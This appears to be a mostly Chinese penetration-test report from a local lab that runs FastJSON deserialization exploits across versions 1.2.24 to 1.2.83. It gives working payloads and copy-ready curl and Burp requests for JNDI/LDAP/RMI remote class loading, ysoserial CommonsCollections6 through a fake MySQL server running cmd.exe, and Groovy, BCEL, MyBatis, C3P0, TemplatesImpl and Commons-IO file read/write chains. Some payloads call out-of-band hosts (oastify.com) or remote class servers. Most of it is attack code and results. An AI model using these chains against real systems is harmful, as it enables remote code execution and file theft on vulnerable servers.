# FastJSON Real Test Run Report

## FastJSON 1.2.68 Commons-IO 文件读写验证（中文记录）

- 测试时间：2026-07-10
- 目标接口：`POST /api/parse`
- 当前版本：Fastjson `1.2.68`
- 运行环境：JDK `1.8.0_191`
- 安全范围：只读取和写入 `<LEGACY_PROJECT_ROOT>\poc-temp`
- 页面 payload 文件：
  - 读文件：`src\main\resources\static\payloads\v168-readfile-local-byte.json`
  - 写文件：`src\main\resources\static\payloads\v168-commons-io-copy-write.json`

### 依赖前置条件

当前 1.2.68 文件读写链不是“只要 Fastjson 版本满足就一定可用”，还必须满足 JDK 和 Commons-IO 类存在条件。

| 类名 | 当前结果 | 说明 |
| --- | --- | --- |
| `jdk.nashorn.api.scripting.URLReader` | 存在 | JDK8 可用，作为读取 `file://` 的输入源 |
| `org.apache.commons.io.input.BOMInputStream` | 存在 | 读文件盲注链使用 |
| `org.apache.commons.io.input.ReaderInputStream` | 存在 | 读写链共同使用 |
| `org.apache.commons.io.input.CharSequenceReader` | 存在 | 读文件正确字节判断使用 |
| `org.apache.commons.io.input.TeeInputStream` | 存在 | 写文件复制链使用 |
| `org.apache.commons.io.input.XmlStreamReader` | 存在 | 触发流读取和复制 |
| `org.apache.commons.io.output.WriterOutputStream` | 存在 | 写文件输出链使用 |
| `org.apache.commons.io.output.FileWriterWithEncoding` | 存在 | 落地到项目临时目录 |
| `org.apache.commons.io.file.Counters` | 不存在 | 说明当前是 Commons-IO `2.0~2.6` 路径，不是 `2.7+` 路径 |

关键结论：当前项目 `pom.xml` 使用 `commons-io:2.6`，所以写文件 payload 必须使用 `WriterOutputStream` 的 `charsetName` 参数；如果写成 `charset`，当前环境会报构造失败。

### POC-1：Commons-IO 报错盲读本地临时文件

- 读取目标：`poc-temp\read\v168-read-proof.txt`
- 文件内容：`FASTJSON_V168_READ_PROOF_20260710`
- 判断目标：第一个字节 `F`，ASCII 为 `70`
- 正确字节 payload：`poc-temp\v168-read-correct-byte.json`
- 错误字节 payload：`poc-temp\v168-read-wrong-byte.json`

Burp 原始 HTTP 请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v168-readfile-local-byte.json 的完整内容粘贴到这里>
```

预期结果：

- 如果猜测字节正确，响应中出现：`JSONException: set property error, org.apache.commons.io.input.CharSequenceReader#charSequence`
- 如果猜测字节错误，响应中出现：`JSONException: not close json text, token : }`

实际结果：

- 正确字节 `70`：命中 `CharSequenceReader#charSequence` 报错，证明第一个字节判断正确。
- 错误字节 `71`：返回 `not close json text`，与正确字节响应不同。
- 结论：在当前 Fastjson `1.2.68` + JDK8 + Commons-IO 2.6 环境下，读文件盲注判断可用。

### POC-2：Commons-IO 复制式写入项目临时文件

- 源文件：`poc-temp\read\v168-write-source.txt`
- 目标文件：`poc-temp\write\v168-commons-io-copy-write-proof.txt`
- 成功 payload：`poc-temp\v168-commons-io-copy-write-charsetname.json`
- 页面 payload：`src\main\resources\static\payloads\v168-commons-io-copy-write.json`

Burp 原始 HTTP 请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v168-commons-io-copy-write.json 的完整内容粘贴到这里>
```

预期结果：

- HTTP 响应中 `success=true`
- `parsedType` 为 `com.alibaba.fastjson.JSONObject`
- 目标文件被写入项目 `poc-temp\write` 目录
- 目标文件开头应为：`FASTJSON_V168_COMMONS_IO_COPY_WRITE_PROOF_20260710`

实际结果：

- 响应：`success=true`
- 目标文件已生成，文件头为：`FASTJSON_V168_COMMONS_IO_COPY_WRITE_PROOF_20260710`
- 写入大小：`8192` 字节
- 结论：在当前 Fastjson `1.2.68` + JDK8 + Commons-IO 2.6 环境下，复制式写文件链可用。

### 失败样例：`charset` 参数不适配当前依赖版本

失败 payload：`poc-temp\v168-commons-io-copy-write.json`

失败响应：

```text
JSONException: create instance error, null, public org.apache.commons.io.output.WriterOutputStream(java.io.Writer,java.lang.String,int,boolean)
```

原因说明：当前依赖是 Commons-IO `2.6`，`WriterOutputStream` 构造和 Fastjson 属性绑定更适配 `charsetName`。使用 `charset` 会导致实例化失败，所以页面保留的可用 payload 已改为 `charsetName` 版本。

### 页面集成复测

- 页面加载文件：
  - `GET /payloads/v168-readfile-local-byte.json`：HTTP `200`
  - `GET /payloads/v168-commons-io-copy-write.json`：HTTP `200`
- 重新发送页面 payload：
  - 读文件 payload：返回 `JSONException: set property error, org.apache.commons.io.input.CharSequenceReader#charSequence`，符合正确字节命中预期。
  - 写文件 payload：返回 `success=true`，目标文件仍写入 `poc-temp\write\v168-commons-io-copy-write-proof.txt`。
- 页面兼容性测试：
  - `test_page_pocs.py`：`26/26 通过`
  - `test_page_compat.py`：Fastjson `1.2.24`、`1.2.47`、`1.2.68`、`1.2.80`、`1.2.83` 兼容标签逻辑全部通过。

## FastJSON 1.2.68 MySQL JDBC 链验证（中文记录）

- 测试时间：2026-07-10
- 目标接口：`POST /api/parse`
- 当前版本：Fastjson `1.2.68`
- 运行环境：JDK `1.8.0_191`
- MySQL Connector/J：`5.1.47`
- 当前链路：`com.mysql.jdbc.JDBC4Connection`
- 安全范围：本轮只做本地连接可达性探测，不发送反序列化对象，不写系统文件。

### 依赖前置条件

| 条件 | 当前结果 | 说明 |
| --- | --- | --- |
| `mysql-connector-java` 版本 | `5.1.47` | 属于资料中的 `5.1.11~5.1.48` 范围 |
| `com.mysql.jdbc.JDBC4Connection` | 存在 | 适用于 MySQL 5.x 链 |
| `com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor` | 待单独探测 | 5.x payload 需要该拦截器触发服务端状态查询 |
| fake MySQL 服务端 | 待接入 | 完整反序列化验证需要专用服务端返回序列化数据 |

### POC-3：MySQL JDBC 本地连接探测

- payload 文件：`poc-temp\v168-mysql-connect-probe.json`
- 本地监听端口：`127.0.0.1:33306`
- 监听结果文件：`poc-temp\v168-mysql-connect-probe-listener.txt`

Burp 原始 HTTP 请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

{
  "@type": "java.lang.AutoCloseable",
  "@type": "com.mysql.jdbc.JDBC4Connection",
  "hostToConnectTo": "127.0.0.1",
  "portToConnectTo": 33306,
  "info": {
    "user": "safe_connect_probe",
    "password": "pass",
    "maxAllowedPacket": "655360",
    "statementInterceptors": "com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor",
    "autoDeserialize": "true",
    "NUM_HOSTS": "1"
  },
  "databaseToConnectTo": "dbname",
  "url": ""
}
```

预期结果：

- 本地监听器收到来自 Java 进程的 TCP 连接。
- HTTP 响应因为监听器不是完整 MySQL 协议服务端而返回 `JDBC4Connection` 构造失败。

实际结果：

- HTTP 响应：`JSONException: create instance error, null, public com.mysql.jdbc.JDBC4Connection(...)`
- 监听器结果：`ACCEPTED 127.0.0.1:61786`
- 结论：当前 Fastjson `1.2.68` + MySQL Connector/J `5.1.47` payload 已进入 JDBC 网络连接阶段；完整反序列化还需要 fake MySQL 服务端配合。

### POC-4：MySQL Fake Server 读取项目临时文件

- fake MySQL 工具目录：`poc-temp\tools\MySQL_Fake_Server`
- 工具配置：`poc-temp\tools\MySQL_Fake_Server\config.json`
- 读取目标：`poc-temp\read\v168-mysql-fileread-proof.txt`
- 目标内容：`FASTJSON_V168_MYSQL_FILEREAD_PROOF_20260710`
- payload 文件：`poc-temp\v168-mysql-fileread-probe.json`
- fake server 输出目录：`poc-temp\mysql-file-output`

Burp 原始 HTTP 请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 poc-temp\v168-mysql-fileread-probe.json 的完整内容粘贴到这里>
```

预期结果：

- fake MySQL 服务端收到 JDBC 登录。
- 用户名 `fileread_<LOCAL_PATH>/v168-mysql-fileread-proof.txt` 触发 LOCAL INFILE 文件读取。
- fake server 在 `poc-temp\mysql-file-output` 保存读取到的 proof 文件。

实际结果：

- fake server 输出文件：`poc-temp\mysql-file-output\<SANITIZED_FILENAME>`
- 文件大小：`44`
- 文件内容：`FASTJSON_V168_MYSQL_FILEREAD_PROOF_20260710`
- 结论：MySQL JDBC payload 已完成 fake MySQL 协议层文件读取交互，且读取范围限制在项目 `poc-temp`。

### POC-5：MySQL JDBC + ServerStatusDiffInterceptor + ysoserial CommonsCollections6

- fake MySQL 工具目录：`poc-temp\tools\MySQL_Fake_Server`
- ysoserial：`<TOOL_DIR>\ysoserial-all.jar`
- Java：`<JDK8_HOME>\bin\java.exe`
- yso 用户名：`mysql_cc6_write`
- yso 类型：`CommonsCollections6`
- 证明文件：`poc-temp\write\v168-mysql-yso-proof.txt`
- payload 文件：
  - 测试文件：`poc-temp\v168-mysql-yso-cc6.json`
  - 页面文件：`src\main\resources\static\payloads\v168-mysql-yso-cc6.json`

fake server 的 `config.json` 关键配置：

```json
{
  "config": {
    "ysoserialPath": "<TOOL_DIR>/ysoserial-all.jar",
    "javaBinPath": "<JDK8_HOME>/bin/java.exe",
    "fileOutputDir": "<LEGACY_PROJECT_ROOT>/poc-temp/mysql-file-output/"
  },
  "yso": {
    "mysql_cc6_write": [
      "CommonsCollections6",
      "cmd.exe /c echo FASTJSON_V168_MYSQL_YSO_PROOF_20260710><LEGACY_PROJECT_ROOT>\\poc-temp\\write\\v168-mysql-yso-proof.txt"
    ]
  }
}
```

Burp 原始 HTTP 请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v168-mysql-yso-cc6.json 的完整内容粘贴到这里>
```

预期结果：

- fake MySQL 服务端收到 `mysql_cc6_write` 登录。
- JDBC `ServerStatusDiffInterceptor` 查询状态时反序列化服务端返回的 CC6 对象。
- 证明文件写入 `poc-temp\write\v168-mysql-yso-proof.txt`。
- HTTP 响应可能为 `success=true`，也可能在后续连接阶段报错；以 proof 文件为最终执行证据。

实际结果：

- HTTP 响应：`success=true`
- `parsedType`：`com.mysql.jdbc.JDBC4Connection`
- 证明文件内容：`FASTJSON_V168_MYSQL_YSO_PROOF_20260710`
- 结论：当前 Fastjson `1.2.68` + MySQL Connector/J `5.1.47` + fake MySQL + ysoserial CC6 链完整可用。执行动作仅写入项目 `poc-temp\write`，未触碰系统关键路径。

## FastJSON 1.2.80 Groovy / AspectJ 验证（中文记录）

- 测试时间：2026-07-10
- 目标接口：`POST /api/parse`
- pom 配置版本：Fastjson `1.2.80`
- `/api/info` 显示版本：`1.2.76`
- 说明：资料中已说明 Fastjson `1.2.76` 之后通过版本探测常显示 `1.2.76`，即使实际依赖是 `1.2.80`。
- 运行环境：JDK `1.8.0_191`
- 安全范围：Groovy 只写 `poc-temp\write\v180-groovy-proof.txt`；AspectJ 只读 `poc-temp\read\v180-aspectj-read-proof.txt`。

### 依赖前置条件

| 类名 | 当前结果 | 说明 |
| --- | --- | --- |
| `groovy.lang.GroovyShell` | 存在 | Groovy 链依赖 |
| `org.codehaus.groovy.tools.javac.JavaStubCompilationUnit` | 存在 | Groovy 远程 classpath 加载触发点 |
| `org.aspectj.ajde.Ajde` | 存在 | AspectJ 依赖存在 |
| `org.aspectj.org.eclipse.jdt.internal.core.BasicCompilationUnit` | 存在 | AspectJ 读文件触发点 |

### POC-6：Groovy ASTTransformation RCE

- 本地 HTTP 目录：`poc-temp\groovy-http`
- 服务文件：`poc-temp\groovy-http\META-INF\services\org.codehaus.groovy.transform.ASTTransformation`
- 恶意类：`poc-temp\groovy-http\GroovyPoc.class`
- HTTP 服务：`http://127.0.0.1:9999/`
- step1 payload：`poc-temp\v180-groovy-step1.json`
- step2 payload：`poc-temp\v180-groovy-step2.json`
- 页面 payload：
  - `src\main\resources\static\payloads\v180-groovy-step1.json`
  - `src\main\resources\static\payloads\v180-groovy-step2.json`

Burp 原始 HTTP 请求包 1：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v180-groovy-step1.json 的完整内容粘贴到这里>
```

Burp 原始 HTTP 请求包 2：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v180-groovy-step2.json 的完整内容粘贴到这里>
```

预期结果：

- step1 将 `CompilationFailedException` 加入相关缓存，响应通常为 `set property error`。
- step2 访问本地 HTTP 服务加载 Groovy ASTTransformation 类。
- `GroovyPoc` 构造时写入 `poc-temp\write\v180-groovy-proof.txt`。

实际结果：

- step1 响应：`JSONException: set property error, org.codehaus.groovy.control.CompilationFailedException#unit`
- step2 响应：`JSONException: create instance error, null, public org.codehaus.groovy.tools.javac.JavaStubCompilationUnit(...)`
- 证明文件内容：`FASTJSON_V180_GROOVY_PROOF_20260710`
- 结论：Groovy 链在当前 Fastjson `1.2.80` 依赖环境下可用，执行动作仅写入项目 `poc-temp`。

### POC-7：AspectJ 报错回显读项目临时文件

- 读取目标：`poc-temp\read\v180-aspectj-read-proof.txt`
- 目标内容：`FASTJSON_V180_ASPECTJ_READ_PROOF_20260710`
- step1 payload：`poc-temp\v180-aspectj-step1.json`
- step2 payload：`poc-temp\v180-aspectj-step2.json`
- step3 payload：`poc-temp\v180-aspectj-step3.json`
- 页面 payload：`src\main\resources\static\payloads\v180-aspectj-readfile.json`

Burp 原始 HTTP 请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

<将 src\main\resources\static\payloads\v180-aspectj-readfile.json 的完整内容粘贴到这里>
```

预期结果：

- 响应中出现 `can not cast to char`。
- 错误信息里的 `contents` 字段回显目标文件内容。

实际结果：

- step1 响应：`success=true`，`parsedType=org.aspectj.org.eclipse.jdt.internal.compiler.lookup.SourceTypeCollisionException`
- step2 响应：`JSONException: autoType is not support. java.lang.Class`
- step3 响应包含：`"contents":"FASTJSON_V180_ASPECTJ_READ_PROOF_20260710\n"`
- 结论：当前环境中，资料里的 step2 被 `java.lang.Class` autoType 拦截，但 step1 + step3 已能完成 AspectJ 报错回显读文件；页面保留的可用 payload 使用 step3，读取范围固定在项目 `poc-temp`。

## FastJSON 1.2.83 验证（中文记录）

- 测试时间：2026-07-10
- 目标接口：`POST /api/parse`
- pom 配置版本：Fastjson `1.2.83`
- `/api/info` 显示版本：`1.2.83`
- 运行环境：JDK `1.8.0_191`

### 基础探测

Burp 原始 HTTP 请求包：

```http
POST /api/parse HTTP/1.1
Host: 127.0.0.1:7070
Content-Type: application/json
Connection: close

{
  "@type": "java.net.Inet4Address",
  "val": "v183-inet4-mmcf3sa9gfcjzlr85j7wvl73suylmba0.oastify.com"
}
```

实际结果：

- HTTP 响应：`success=true`
- `parsedType`：`java.net.Inet4Address`
- `parsedData`：`v183-inet4-mmcf3sa9gfcjzlr85j7wvl73suylmba0.oastify.com/<REDACTED_IP>`
- 结论：简单 Inet4Address DNS 探测在当前 1.2.83 靶场仍可触发解析。

资料中的“双 DNS 版本差异”payload 在当前页面端点返回：

```text
JSONException: syntax error
```

原因说明：该 payload 使用 Fastjson 非标准 JSON 语法，当前整理出的写法未被 `/api/parse` 正常接受；页面中不应把这条作为已验证可用 POC。

### 历史链在 1.2.83 下的实测结论

| POC | 1.2.83 实测结果 | 说明 |
| --- | --- | --- |
| `v147-bcel` | 不可用 | `autoType is not support. java.lang.Class` |
| `v168-readfile` | 不可用 | `autoType is not support. org.apache.commons.io.input.BOMInputStream` |
| `v180-aspectj` | 不可用 | `autoType is not support. org.aspectj.org.eclipse.jdt.internal.compiler.env.ICompilationUnit` |
| `v168-mysql` | 可用 | fake MySQL + CC6 成功写入 proof |
| `v180-groovy` | 可用 | 本地 HTTP 加载 Groovy ASTTransformation 成功写入 proof |

### POC-8：1.2.83 下 MySQL JDBC + fake MySQL + CC6

- payload：`src\main\resources\static\payloads\v168-mysql-yso-cc6.json`
- fake MySQL：`poc-temp\tools\MySQL_Fake_Server`
- 证明文件：`poc-temp\write\v168-mysql-yso-proof.txt`

实际结果：

- HTTP 响应：`success=true`
- `parsedType`：`com.mysql.jdbc.JDBC4Connection`
- 证明文件内容：`FASTJSON_V168_MYSQL_YSO_PROOF_20260710`
- 结论：在当前靶场配置中，MySQL JDBC 链不仅适用于 1.2.68，也适用于 1.2.83。

### POC-9：1.2.83 下 Groovy ASTTransformation

- step1：`src\main\resources\static\payloads\v180-groovy-step1.json`
- step2：`src\main\resources\static\payloads\v180-groovy-step2.json`
- HTTP 类目录：`poc-temp\tools\groovy-http`
- 证明文件：`poc-temp\write\v180-groovy-proof.txt`

实际结果：

- step1 响应：`JSONException: set property error, org.codehaus.groovy.control.CompilationFailedException#unit`
- step2 响应：`JSONException: create instance error, null, public org.codehaus.groovy.tools.javac.JavaStubCompilationUnit(...)`
- 证明文件内容：`FASTJSON_V180_GROOVY_PROOF_20260710`
- 结论：在当前靶场配置中，Groovy 链不仅适用于 1.2.80，也适用于 1.2.83。

## Baseline Confirmation

- Time: 2026-07-10 00:27
- Target: `http://localhost:7070`
- Proxy: Burp `127.0.0.1:8080`
- Payloads sent: none
- File read/write: none
- Callback/OOB: none

### `/api/info`

- Result: PASS
- FastJSON: `1.2.68`
- JDK: `17.0.12`
- OS: `Windows 11`
- autoType enabled at runtime: `true`
- `JdbcRowSetImpl`: available
- `TomcatDBCP`: available
- `BCEL ClassLoader`: unavailable

### `/`

- Result: PASS
- HTTP status: `200`
- Response size: `35031` bytes

## FastJSON 1.2.24 DNS/OOB Detection

- Time: 2026-07-10 00:34
- Target endpoint: `POST /api/parse`
- Proxy: Burp `127.0.0.1:8080`
- Collaborator marker: `v124-dns-001.mmcf3sa9gfcjzlr85j7wvl73suylmba0.oastify.com`
- File read/write: none
- Command execution: none

### HTTP Result

- Result: REQUEST_SENT
- HTTP response: JSON error response from FastJSON/JDK type conversion
- Local impact: none

### Collaborator Result

- Status: CONFIRMED
- Expected signal: DNS interaction containing `v124-dns-001`

## FastJSON 1.2.24 JdbcRowSetImpl JNDI Trigger

- Time: 2026-07-10 00:36
- Target endpoint: `POST /api/jndi`
- Proxy: Burp `127.0.0.1:8080`
- Collaborator marker: `v124-jndi-001.mmcf3sa9gfcjzlr85j7wvl73suylmba0.oastify.com`
- File read/write: none
- Command execution: none
- Remote class loading: none

### HTTP Result

- Result: BLOCKED_BY_RUNTIME
- Reason: JDK 17 module restriction blocks reflective access to `com.sun.rowset.JdbcRowSetImpl`
- Local impact: none

### Collaborator Result

- Status: NOT_RECEIVED
- Expected signal: DNS/JNDI interaction containing `v124-jndi-001`
- Conclusion: JDK 17 blocked `JdbcRowSetImpl` before an outbound Collaborator interaction was observed.

## FastJSON 1.2.24 JNDI High-JDK Runtime Bypass Attempt

- Time: 2026-07-10 00:43
- Target endpoint: `POST /api/jndi`
- Proxy: Burp `127.0.0.1:8080`
- FastJSON: `1.2.24`
- JDK: `17.0.12`
- JVM runtime parameters:
  - `--add-exports=java.sql.rowset/com.sun.rowset=ALL-UNNAMED`
  - `--add-opens=java.sql.rowset/com.sun.rowset=ALL-UNNAMED`
  - `--add-opens=java.sql.rowset/javax.sql.rowset=ALL-UNNAMED`
- Code adjustment:
  - `/api/jndi` now calls `ParserConfig.setAsmEnable(false)` before parsing.
- File read/write: none
- Command execution: none

### Local Listener Verification

- Target JNDI URL: `ldap://127.0.0.1:1389/SafeTest`
- Result: PASS
- Evidence: one-shot local TCP listener returned `ACCEPTED`
- Meaning: the payload reached the real JNDI connection stage after runtime/module and ASM adjustments.

### Collaborator Verification

- Collaborator marker: `v124-jndi-open-003.mmcf3sa9gfcjzlr85j7wvl73suylmba0.oastify.com`
- HTTP client result: timeout while waiting for remote LDAP/JNDI response
- Status: CONFIRMED
- Expected signal: DNS or LDAP/HTTP interaction containing `v124-jndi-open-003`

## Runtime Switch To JDK 8

- Time: 2026-07-10 00:57
- Runtime: `<JDK8_HOME>`
- FastJSON: `1.2.24`
- Start method: Maven `spring-boot:run` with `JAVA_HOME` and `Path` pointing to JDK 8
- File read/write outside project temp: none

### `/api/info`

- Result: PASS
- JDK: `1.8.0_191`
- OS reported by JVM: `Windows 10`
- `JdbcRowSetImpl`: available
- `TomcatDBCP`: available
- `BCEL ClassLoader`: available

## FastJSON 1.2.24 JNDI RCE Proof On JDK 8

- Time: 2026-07-10 01:06
- Target endpoint: `POST /api/jndi`
- FastJSON: `1.2.24`
- Runtime: `JDK 1.8.0_191`
- JVM properties:
  - `com.sun.jndi.ldap.object.trustURLCodebase=true`
  - `com.sun.jndi.rmi.object.trustURLCodebase=true`
- JNDI tool: `JNDI-Injection-Exploit-1.0-SNAPSHOT-all.jar`
- JNDI URL used: `ldap://127.0.0.1:1389/2nhogo`
- Command executed by payload:
  - `cmd.exe /c echo FASTJSON_JDK8_TRUST_RCE_PROOF_20260710><LEGACY_PROJECT_ROOT>/poc-temp/write/rce-proof.txt`
- File written:
  - `<LEGACY_PROJECT_ROOT>\poc-temp\write\rce-proof.txt`
- File content:
  - `FASTJSON_JDK8_TRUST_RCE_PROOF_20260710`
- Result: CONFIRMED

### Safety

- The command only wrote a proof file under project `poc-temp`.
- No system path, user document, startup path, or web root was modified.
- JNDI tool was stopped after the test.

## Notes

- Baseline only confirmed service state and page availability.
- No exploit payload was sent in this step.

## FastJSON 1.2.47 BCEL / MyBatis / C3P0 Proofs

- Time: 2026-07-10 14:31-14:42
- Target endpoint: `POST /api/parse`
- Proxy: Burp `127.0.0.1:8080`
- Runtime: `JDK 1.8.0_191`
- FastJSON: `1.2.47`
- Embedded Tomcat: `8.5.42`
- File read/write outside project temp: none

### BCEL + Class Cache Bypass

- Payload file: `src/main/resources/static/payloads/v147-bcel-real.json`
- File written: `<LEGACY_PROJECT_ROOT>\poc-temp\write\v147-bcel-proof.txt`
- File content: `FASTJSON_V147_BCEL_PROOF_20260710`
- Result: CONFIRMED

### MyBatis + BCEL

- Payload file: `src/main/resources/static/payloads/v147-mybatis-single.json`
- Trigger form: single JSON array; cache classes first, then `$ref` to `$[2].connection`
- Expected terminal error: `ClassCastException: $$BCEL$$... cannot be cast to java.sql.Driver`
- File written: `<LEGACY_PROJECT_ROOT>\poc-temp\write\v147-mybatis-single-proof.txt`
- File content: `FASTJSON_V147_MYBATIS_SINGLE_PROOF_20260710`
- Result: CONFIRMED

### C3P0 Second Deserialization

- Payload file: `src/main/resources/static/payloads/v147-c3p0-real.json`
- Generator: `poc-temp\C3p0PayloadGen.java`
- Expected terminal error: `JSONException: set property error, userOverridesAsString`
- File written: `<LEGACY_PROJECT_ROOT>\poc-temp\write\v147-c3p0-proof.txt`
- File content: `FASTJSON_V147_C3P0_PROOF_20260710`
- Result: CONFIRMED

### Clean Restart Verification

- The service was restarted after the payload files were added to the page.
- The three payload files above were resent after restart and all proof files were written again.
- `test_page_pocs.py`: `26/26 PASS`
- `test_page_compat.py`: PASS for `1.2.24`, `1.2.47`, `1.2.68`, `1.2.80`, `1.2.83`

### Safety

- All commands only wrote marker files under project `poc-temp\write`.
- No system path, user document, startup path, or web root was modified.

## 已确认 POC 发包清单（中文）

本节整理已经真实验证过的发包内容。所有 destructive 行为都被限制为写入项目目录下的 `poc-temp\write` 证明文件；没有读取或修改系统重要文件。

统一请求头：

```http
Content-Type: application/json
```

如果需要经过 Burp，统一使用：

```powershell
curl.exe -x http://127.0.0.1:8080 -H "Content-Type: application/json" --data-binary "@<payload-file>" http://127.0.0.1:7070<endpoint>
```

### POC-01：Dnslog 探测 Fastjson 解析触发

- 适用版本：已在 `1.2.24` 验证，页面中作为探测型 POC 使用。
- 目标接口：`POST /api/parse`
- 完整请求体：

```json
{
  "@type": "java.net.Inet4Address",
  "val": "v124-dns-001.mmcf3sa9gfcjzlr85j7wvl73suylmba0.oastify.com"
}
```

- 预期结果：
  - HTTP 侧可能返回 Fastjson/JDK 类型转换相关错误或 `parsedType=java.net.Inet4Address`。
  - Burp Collaborator 应出现包含 `v124-dns-001` 的 DNS 记录。
- 安全影响：不写文件，不执行命令，只触发 DNS 查询。

### POC-02：1.2.24 JdbcRowSetImpl JNDI 触发

- 适用版本：`Fastjson <= 1.2.24`
- 目标接口：`POST /api/jndi`
- 完整请求体文件：`poc-temp\v124-jndi-jdk8-ldap.json`
- 当前文件内容示例：

```json
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://127.0.0.1:1389/xinlax","autoCommit":true}
```

- 可复制 curl：

```powershell
curl.exe -x http://127.0.0.1:8080 -H "Content-Type: application/json" --data-binary "@<LEGACY_PROJECT_ROOT>\poc-temp\v124-jndi-jdk8-ldap.json" http://127.0.0.1:7070/api/jndi
```

- 预期结果：
  - JNDI 工具或监听器收到 LDAP 查询。
  - 如果 JNDI 服务返回执行类，证明文件应写入 `poc-temp\write\rce-proof.txt`。
  - 已验证证明内容：`FASTJSON_JDK8_TRUST_RCE_PROOF_20260710`。
- 注意：
  - 需要 JDK8 和 JNDI 服务。
  - 不要把命令改成系统目录写入，测试命令只允许写 `poc-temp\write`。

### POC-03：1.2.24 Tomcat JNDI 高版本绕过链

- 适用版本：`Fastjson <= 1.2.24`
- 依赖条件：`tomcat-dbcp:8.5.42`，Tomcat/SpringBoot 相关类在 classpath 中。
- 目标接口：`POST /api/jndi`
- 完整请求体文件：`poc-temp\tomcat-bypass-rmi-payload.json`
- 当前文件内容：

```json
{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://127.0.0.1:1099/purwss","autoCommit":true}
```

- 可复制 curl：

```powershell
curl.exe -x http://127.0.0.1:8080 -H "Content-Type: application/json" --data-binary "@<LEGACY_PROJECT_ROOT>\poc-temp\tomcat-bypass-rmi-payload.json" http://127.0.0.1:7070/api/jndi
```

- 预期结果：
  - JNDI 工具收到 RMI lookup：`purwss`。
  - 应用响应中可能出现 `JSONException: set property error, autoCommit`。
  - 证明文件应写入 `poc-temp\write\tomcat-bypass-proof.txt`。
  - 已验证证明内容：`FASTJSON_TOMCAT_BYPASS_PROOF_20260710`。

### POC-04：1.2.24 BCEL BasicDataSource RCE

- 适用版本：`Fastjson <= 1.2.24`
- 依赖条件：`tomcat-dbcp:8.5.42`，JDK8 内置 BCEL ClassLoader 可用。
- 目标接口：`POST /api/bcel`
- 完整请求体文件：`src\main\resources\static\payloads\bcel-payload-ref.json`
- 可复制 curl：

```powershell
curl.exe -x http://127.0.0.1:8080 -H "Content-Type: application/json" --data-binary "@<LEGACY_PROJECT_ROOT>\src\main\resources\static\payloads\bcel-payload-ref.json" http://127.0.0.1:7070/api/bcel
```

- 预期结果：
  - HTTP 响应可能出现 `SQLException: Cannot create JDBC driver... for connect URL 'null'`，这是触发 getter 后的终止错误。
  - 证明文件应写入 `poc-temp\write\bcel-proof.txt`。
  - 已验证证明内容：`FASTJSON_BCEL_PROOF_20260710`。

### POC-05：1.2.24 TemplatesImpl RCE

- 适用版本：`Fastjson <= 1.2.24`
- 目标接口：`POST /api/templates`
- 前置条件：接口使用 `Feature.SupportNonPublicField` 解析。
- 完整请求体文件：`src\main\resources\static\payloads\v124-templates-real.json`
- 可复制 curl：

```powershell
curl.exe -x http://127.0.0.1:8080 -H "Content-Type: application/json" --data-binary "@<LEGACY_PROJECT_ROOT>\src\main\resources\static\payloads\v124-templates-real.json" http://127.0.0.1:7070/api/templates
```

- 预期结果：
  - HTTP 响应可能是成功解析，也可能在 Templates 初始化后抛出终止错误。
  - 证明文件应写入 `poc-temp\write\encoder-tool-proof.txt`。
  - 已验证证明内容：`ENCODER_TOOL_OK`。

### POC-06：1.2.47 BCEL + Class 缓存绕过

- 适用版本：`1.2.36 <= Fastjson <= 1.2.47`
- 依赖条件：`tomcat-dbcp:8.5.42`，JDK8 内置 BCEL ClassLoader 可用。
- 目标接口：`POST /api/parse`
- 完整请求体文件：`src\main\resources\static\payloads\v147-bcel-real.json`
- 可复制 curl：

```powershell
curl.exe -x http://127.0.0.1:8080 -H "Content-Type: application/json" --data-binary "@<LEGACY_PROJECT_ROOT>\src\main\resources\static\payloads\v147-bcel-real.json" http://127.0.0.1:7070/api/parse
```

- POC 结构摘要：
  - 先用 `java.lang.Class` 缓存 `org.apache.tomcat.dbcp.dbcp2.BasicDataSource`。
  - 再缓存 `com.sun.org.apache.bcel.internal.util.ClassLoader`。
  - 最后通过 `$ref: $.x.y.c.connection` 触发 `BasicDataSource#getConnection()`。
- 预期结果：
  - HTTP 可能返回 `success=true` 或 JDBC 终止错误；关键判断以证明文件为准。
  - 证明文件应写入 `poc-temp\write\v147-bcel-proof.txt`。
  - 已验证证明内容：`FASTJSON_V147_BCEL_PROOF_20260710`。

### POC-07：1.2.47 MyBatis + BCEL 单请求链

- 适用版本：`1.2.31 <= Fastjson <= 1.2.47`
- 依赖条件：`mybatis:3.5.5`，JDK8 内置 BCEL ClassLoader 可用。
- 目标接口：`POST /api/parse`
- 完整请求体文件：`src\main\resources\static\payloads\v147-mybatis-single.json`
- 可复制 curl：

```powershell
curl.exe -x http://127.0.0.1:8080 -H "Content-Type: application/json" --data-binary "@<LEGACY_PROJECT_ROOT>\src\main\resources\static\payloads\v147-mybatis-single.json" http://127.0.0.1:7070/api/parse
```

- POC 结构摘要：
  - 同一个 JSON 数组内先缓存 `ClassLoader` 和 `UnpooledDataSource`。
  - 第 3 个元素构造 `org.apache.ibatis.datasource.unpooled.UnpooledDataSource`。
  - 第 4 个元素使用 `$ref: $[2].connection` 触发 getter。
- 预期结果：
  - HTTP 响应预期出现 `SQLException: Error setting driver on UnpooledDataSource`。
  - 终止错误中通常包含 `ClassCastException: $$BCEL$$... cannot be cast to java.sql.Driver`。
  - 证明文件应写入 `poc-temp\write\v147-mybatis-single-proof.txt`。
